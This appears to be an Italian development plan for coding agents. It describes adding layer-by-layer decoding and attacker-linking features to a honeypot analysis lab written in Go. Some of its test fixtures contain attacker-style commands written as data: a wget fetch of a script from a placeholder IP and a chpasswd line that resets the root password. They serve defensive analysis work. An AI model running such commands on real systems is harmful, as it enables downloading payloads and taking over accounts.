# Trace e Decode — piano di lavoro

> **Per gli agenti:** SUB-SKILL RICHIESTA: superpowers:subagent-driven-development o superpowers:executing-plans, compito per compito. I passi usano le caselle (`- [ ]`).

**Obiettivo:** nel Laboratorio, togliere uno strato di codifica alla volta (Decode) e collegare due attacchi indicando il frammento che li tradisce (Trace).

**Architettura:** tutto dentro `brain`. Decode è una funzione pura; `lab.json` conserva solo la catena di attrezzi e il testo si ricalcola. Trace controlla un frammento rileggendo i registri al momento, senza indici in memoria. La pagina è `lab.html`, con quattro API private in più.

**Tecnologie:** Go 1.22, solo libreria standard; HTML, CSS e JavaScript senza librerie.

**Progetto:** `docs/superpowers/specs/2026-12-22-trace-decode-design.md` · **Riferimento visivo:** `docs/superpowers/specs/2026-12-22-trace-decode-anteprima.html`

## Vincoli generali

- Codice, commenti, testi della pagina, commit e PR in **inglese**. Documenti di progetto in italiano.
- Nessuna AI, nessuna connessione in uscita, niente eseguito, nessun ban.
- Decode: attrezzi `base64`, `hex`, `url`, `gzip`, `xor:1`…`xor:255`. Risultato al massimo **64 KB**, al massimo **8** strati.
- Trace: **Weak** fino all'**1%** degli attaccanti con testo nei registri. XP **30** se regge il primo frammento provato, altrimenti **10**; una volta per coppia. Decode non dà XP.
- Lavagna: i **12** ceppi più recenti, più i pezzi scelti e collegati.
- La pagina non suggerisce mai dove guardare e scrive che un legame è un indizio, non una prova di identità.
- Niente sulla pagina pubblica, nemmeno negli avvisi. API con `auth`, POST e `X-Atlas: 1`.
- Dati di prova inventati, IP solo RFC 5737. Mai dati raccolti, password o indirizzi veri nel repository.
- Il codice di `lab*.go` si chiama con `b.mu` già preso. Unica eccezione, scritta nel commento: `labTrace`.

## Attenzioni per la revisione

1. **Una password dentro un testo codificato** non deve uscire in chiaro dalle API né diventare un frammento. → Compiti 2 e 4
2. **Una bomba gzip** o una catena inventata non deve consumare memoria né bloccare `brain`. → Compito 1
3. **Un frammento usato da altri, ma codificato**, non deve risultare unico. → Compito 5
4. **Lettura dei registri lenta:** nel frattempo la dashboard continua a rispondere. → Compito 6
5. **Un reperto chiuso mentre è collegato**, anche in un'altra scheda: niente legami orfani, doppi o con sé stesso, niente XP due volte. → Compito 6

## File

| File | Compito |
|---|---|
| `brain/labdecode.go` (nuovo) | Togliere strati: funzioni pure |
| `brain/labtrace.go` (nuovo) | Frammenti, conteggio nei registri, legami, gruppi |
| `brain/lab.go`, `labstrain.go` | Campi nuovi, passaggio da reperto a ceppo |
| `brain/labapi.go` | Le API nuove |
| `brain/labload.go` | Lettore dei registri condiviso con Trace |
| `brain/game.go` | Due obiettivi |
| `brain/public/lab.html` | Banco e lavagna |

---

## Parte 1: Decode

### Compito 1: togliere uno strato

**File:** crea `brain/labdecode.go`, `brain/labdecode_test.go`

**Produce:**
- `labPeel(in []byte, how string) ([]byte, error)`
- `labPeelAll(text string, chain []string) ([]byte, error)`, con errore oltre 8 strati
- `labReadable(b []byte) bool`: UTF-8 valido, almeno 4 byte, almeno 95% stampabile
- `labEncoded(s string) bool`: sembra codificato
- `labPeelAuto(text string) string`: testo più ciò che si legge togliendo da solo base64, hex e gzip, al massimo 3 strati

- [ ] **Test che falliscono:**
  - `TestLabPeel`: ogni attrezzo restituisce il testo di partenza; base64 e hex prendono la sequenza più lunga della riga; hex accetta anche `\x41\x42`; base64 e gzip troncati restituiscono la parte leggibile.
  - `TestLabPeelRefuses`: attrezzo sbagliato, `xor:0`, `xor:256`, `rot13`, catena di 9 → errore.
  - `TestLabPeelBomb`: 50 MB di zeri compressi → al massimo 65.536 byte.
  - `TestLabEncoded`: sì per base64 di 24 o più caratteri con lettere minuscole e maiuscole o cifre, 6 `\xNN`, 4 `%NN`, 32 cifre esadecimali; no per `cat /proc/cpuinfo` e per un percorso lungo tutto minuscolo.
  - `TestLabPeelAuto`: base64 di gzip di `wget http://203.0.113.5/c4d91a/x` contiene `c4d91a`.
- [ ] `cd brain && go test -run LabPeel\|LabEncoded ./...` → FAIL.
- [ ] **Codice.** Gzip legge attraverso `io.LimitReader(…, 64<<10)` e accetta `io.ErrUnexpectedEOF` se ha già prodotto qualcosa.
- [ ] Test → PASS. Commit `Peel one layer of encoding at a time`.

### Compito 2: salvare e servire la decodifica

**File:** modifica `brain/lab.go`, `labstrain.go`, `labapi.go`; test `brain/labdecode_test.go`, `labapi_test.go`

**Consuma:** `labPeelAll`, `labReadable`, `labEncoded`.
**Produce:**
- `type labDecoded struct { Step int; Chain []string }` (json `step`, `chain`); campo `Decoded []labDecoded` (`json:"decoded,omitempty"`) in `labFind` e `labStrain`
- `(b *brain) labDecode(id string, step int, chain []string, preview bool) (labLayer, error)`
- `type labLayer struct { Chain []string; Text, Hex string; More bool }` (json minuscolo): `Text` se leggibile, altrimenti `Hex` con i primi 96 byte
- `labDecodedText(step string, chain []string) string`: testo leggibile e **mascherato**, tagliato a 16 KB, `""` se non leggibile
- `POST /api/lab/decode` con `{id, step, chain, preview}`

- [ ] **Test che falliscono:**
  - `TestLabDecodeSaves`: la catena è in `lab.json` dopo il ricaricamento, il testo decodificato no; catena vuota cancella; `preview` non salva; vale per reperti e ceppi; id sconosciuto → `errLabGone`; passo fuori limite → 400.
  - `TestLabDecodeHidesPasswords`: base64 di `echo "root:Summer-2031-x"|chpasswd` → `Summer-2031-x` non compare in nessuna risposta.
  - `TestLabDecodeFollowsTheVerdict`: con "new" e "variant" la catena passa al ceppo insieme ai `Steps`.
  - `TestLabReadsAnOldFile`: un `lab.json` della v1.26.0 si carica senza cambiamenti.
  - `/api/lab/decode` aggiunta all'elenco di `TestLabAPI`: 401 senza password, 405 senza `X-Atlas`, 404 sul lato pubblico.
- [ ] Test → FAIL.
- [ ] **Codice.** La maschera è `labMask(strings.Split(testo, "\n"))`; gli strati successivi partono dai byte originali, non dal testo mascherato. `labView` aggiunge a reperti e ceppi `encoded []int`, i passi che sembrano codificati, e il testo leggibile di ogni catena salvata.
- [ ] Test → PASS. Commit `Keep what was decoded with its find or strain`.

### Compito 3: il banco nell'autopsia

**File:** modifica `brain/public/lab.html`; test `brain/lab_page_test.go`

- [ ] **Test che falliscono:** `TestLabPage` controlla che la pagina contenga `api/lab/decode` e non contenga `atob(` né `DecompressionStream`: la conversione sta in un posto solo.
- [ ] Test → FAIL.
- [ ] **Pagina**, come nell'anteprima: **Decode** solo sui passi in `encoded`; catena visibile, attrezzi, Undo, Close. Messaggi: `Base64 does not open this.`, `Off comes a layer, but it is not text yet.`, `Readable, but there is more underneath.`, `Readable.` La manopola XOR usa `preview` con 80 ms di pausa, scarta le risposte arrivate fuori ordine e salva solo con **Keep**. Errore di rete: resta l'ultimo strato.
- [ ] Test → PASS. **Browser** con `brain` locale e dati inventati: due strati, attrezzo sbagliato, XOR, ricarica della pagina con catena salvata, testo con `<img onerror>` e `\u202e`; 1280 e 375; sola tastiera, con il fuoco che resta sull'attrezzo premuto; console pulita.
- [ ] Commit `Add the decode bench to the autopsy`.

---

## Parte 2: Trace

### Compito 4: i frammenti

**File:** crea `brain/labtrace.go`, `brain/labtrace_test.go`

**Consuma:** `labDecodedText`, `reLabMasked`.
**Produce:**
- `type labPart struct { T string; Frag bool }` (json `t`, `frag`)
- `labSplit(line string) []labPart`: unendo i `T` si riottiene la riga
- `labCommon(frag string) bool`
- `type labPiece struct { ID, Name string; Strain bool; Traps, IPs []string; Lines []labPieceLine }`, `type labPieceLine struct { Parts []labPart; Chain []string }`
- `(b *brain) labPieceOf(id string) *labPiece`: passi più testi decodificati

- [ ] **Test che falliscono:**
  - `TestLabSplit`: `wget -q http://203.0.113.5/c4d91a/x.sh` dà i frammenti `wget`, `203.0.113.5`, `c4d91a`, `x.sh`; un blocco base64 o una chiave da 40 o più caratteri è un solo frammento; password mascherate e `<PASSWORD>` non sono frammenti; unione identica alla riga, anche con UTF-8 rovinato.
  - `TestLabCommon`: sì per `alpine`, `chpasswd`, `x86_64`, `HISTFILE`, `privileged`, `postgres`, `base64`, `authorized_keys`, per ciò che ha meno di 5 caratteri e per i numeri che non sono un IP (`20221208`, `1.35.0`); no per `c4d91a` e `203.0.113.5`.
- [ ] Test → FAIL.
- [ ] **Codice.** Frammento: `[A-Za-z0-9+/=]{40,}` con almeno una maiuscola e una cifra, altrimenti `[\w.-]{3,}`. L'elenco delle parole comuni parte da quello dell'anteprima, senza distinzione tra maiuscole e minuscole.
- [ ] Test → PASS. Commit `Split scripts into fragments that can link them`.

### Compito 5: contare chi altro lo usa

**File:** modifica `brain/labload.go`, `labtrace.go`; test `brain/labload_test.go`, `labtrace_test.go`

**Produce:**
- `labEachLog(shellLog, luresLog string, max int64, see func(at time.Time, trap, ip, text string))`, usata anche da `labBackfill`
- `labWhoUses(shellLog, luresLog, frag string, skip map[string]bool) (others, checked int)`: `checked` conta gli attaccanti con testo, esclusi quelli in `skip`

- [ ] **Test che falliscono:** `TestLabWhoUses` con registri inventati, uno compresso: conta gli IP e non le righe; salta `skip`; trova il frammento anche dentro base64 e gzip; `c4d91a` non corrisponde a `c4d91abc`; file mancanti → `0, 0`.
- [ ] Test → FAIL.
- [ ] **Codice.** Estrai la lettura da `labBackfill` senza cambiarne il risultato: `TestLabBackfill` resta verde. Per ogni testo, prima un `strings.Contains` veloce, poi `labSplit` sul testo e, se `labEncoded`, su `labPeelAuto`.
- [ ] Test → PASS. Commit `Count who else uses a fragment, from the logs`.

### Compito 6: legami, gruppi e XP

**File:** modifica `brain/lab.go`, `labtrace.go`, `labstrain.go`, `game.go`; test `brain/labtrace_test.go`, `game_test.go` (54 → 56 obiettivi)

**Consuma:** `labPieceOf`, `labCommon`, `labWhoUses`.
**Produce:**
- `type labLink struct { A, B, Frag, T string }`; in `labState`: `Links []labLink`, `Names map[string]string` (pezzo → nome del gruppo), `Tries map[string]int` (chiave `A|B` ordinata)
- `(b *brain) labTrace(a, c, frag string) (labAnswer, error)`: **prende da sé `b.mu`**
- `type labAnswer struct { Kind string; Others, Checked, XP int }`, con `Kind` = `holds`, `weak`, `common`, `many`, `one-side`, `tied`
- `(b *brain) labTies() [][2]string`, `labGroups() []labGroup`, `labNameGroup(id, name string) error`
- `type labGroup struct { Name string; Pieces []string }`

- [ ] **Test che falliscono:**
  - `TestLabTraceAnswers`: un caso per ogni `Kind`; `weak` con 1 altro su 100, `many` con 2 su 100.
  - `TestLabTraceXP`: 30 al primo colpo, 10 dopo un errore; la stessa coppia una seconda volta 0 e nessun legame doppio.
  - `TestLabTraceTied`: pezzi con un IP in comune, o una variante con il suo ceppo → `tied`, 0 XP, nessun legame salvato.
  - `TestLabTraceFollowsTheVerdict`: reperto → ceppo o variante sposta legami, tentativi e nome; toglie doppioni e legami con sé stesso; "rumore" li cancella.
  - `TestLabTraceGroups`: tre pezzi in catena sono un gruppo; unendo due gruppi vince il nome di quello con il legame più vecchio; nome oltre 60 caratteri → errore.
  - `TestLabTraceDoesNotBlock`: durante la lettura dei registri `b.mu` è libero; un pezzo chiuso nel frattempo → `errLabGone`, senza XP.
  - `TestLabStaysPrivate` esteso: nessun legame né avviso sul lato pubblico.
- [ ] Test → FAIL.
- [ ] **Codice.** `labTrace`: con `b.mu` valida e copia i pezzi; senza `b.mu` legge i registri, una lettura alla volta con un mutex suo; di nuovo con `b.mu` ricontrolla e registra. Contano come tentativi tutte le risposte tranne `tied`. Obiettivi in `game.go`: `lab_first_link` "Red string" (1 legame) e `lab_cross_link` "Same hands?" (un legame tra pezzi senza trappole in comune).
- [ ] Test, anche con `-race` → PASS. Commit `Link two finds by the fragment that gives them away`.

### Compito 7: le API

**File:** modifica `brain/labapi.go`; test `brain/labapi_test.go`

**Produce:** `GET /api/lab` con `links`, `ties`, `groups`; `POST /api/lab/pair` `{a, b}` → `{sides: [labPiece, labPiece]}`; `POST /api/lab/trace` `{a, b, frag}` → `labAnswer`; `POST /api/lab/group` `{id, name}`.

- [ ] **Test che falliscono:** 401, 405 e 404 come le altre; pezzo chiuso → 409; `a` uguale a `b` → 400; frammento non presente nei pezzi → `one-side`; `/pair` non rivela conteggi né frammenti in comune.
- [ ] Test → FAIL. **Codice.** `post` guadagna una variante che non prende `b.mu`, per `/trace`. Test → PASS.
- [ ] Commit `Serve the trace board`.

### Compito 8: la lavagna

**File:** modifica `brain/public/lab.html`; test `brain/lab_page_test.go`

- [ ] **Test che fallisce:** la pagina contiene `api/lab/trace` e la frase `not proof of who they are`.
- [ ] Test → FAIL.
- [ ] **Pagina**, come nell'anteprima, ma con i pezzi divisi dal server. Inoltre:
  - linee tratteggiate per `ties`, piene per `links`;
  - **Decode** disponibile anche accanto a un ceppo, per quelli catalogati prima di questa versione;
  - numeri sempre visibili nella risposta, con `in the logs still on disk`;
  - `Checking the logs…` durante l'attesa e un solo controllo alla volta;
  - lavagna vuota: `Trace needs at least two finds or strains.`;
  - dopo un legame il fuoco va sulla risposta (difetto noto dell'anteprima);
  - scrivere un nome di gruppo non viene interrotto dagli aggiornamenti in arrivo.
- [ ] Test → PASS. **Browser**: tutte le risposte, gruppo di tre, 40 reperti, 409 con due schede, 1280 e 375, sola tastiera, movimento ridotto, console pulita.
- [ ] Commit `Add the trace board to the lab`.

### Compito 9: documentazione e controllo finale

**File:** modifica `README.md`; aggiungi `docs/images/trace.png` con dati inventati

- [ ] README, sezione **Lab**: Decode, Trace, cosa vuol dire "Holds", differenza dalle Botnet families. Aggiorna gli XP e il numero di obiettivi (54 → 56).
- [ ] `go vet ./... && go test -race ./...` in `brain` e `lures`; `gofmt -l brain lures` vuoto; `python3 -m unittest discover -s scripts -p 'test_*.py'` → PASS.
- [ ] Cerca nel diff IP non RFC 5737, password e dati raccolti → nessuno.
- [ ] Commit `Document decode and trace`.

## Dopo il codice

1. Revisione dell'intero ramo da parte di chi non l'ha scritto.
2. **Approvazione dell'utente** per PR, unione e rilascio, in un'unica versione.
3. Sul server: versione e `healthz`, servizi attivi, API nuove protette da password, `lab.json` di prima ancora intero.
4. Tempo di un controllo sui registri veri (24 MB il 22 dicembre): atteso sotto 2 secondi. Se è di più, si valuta una copia in memoria.
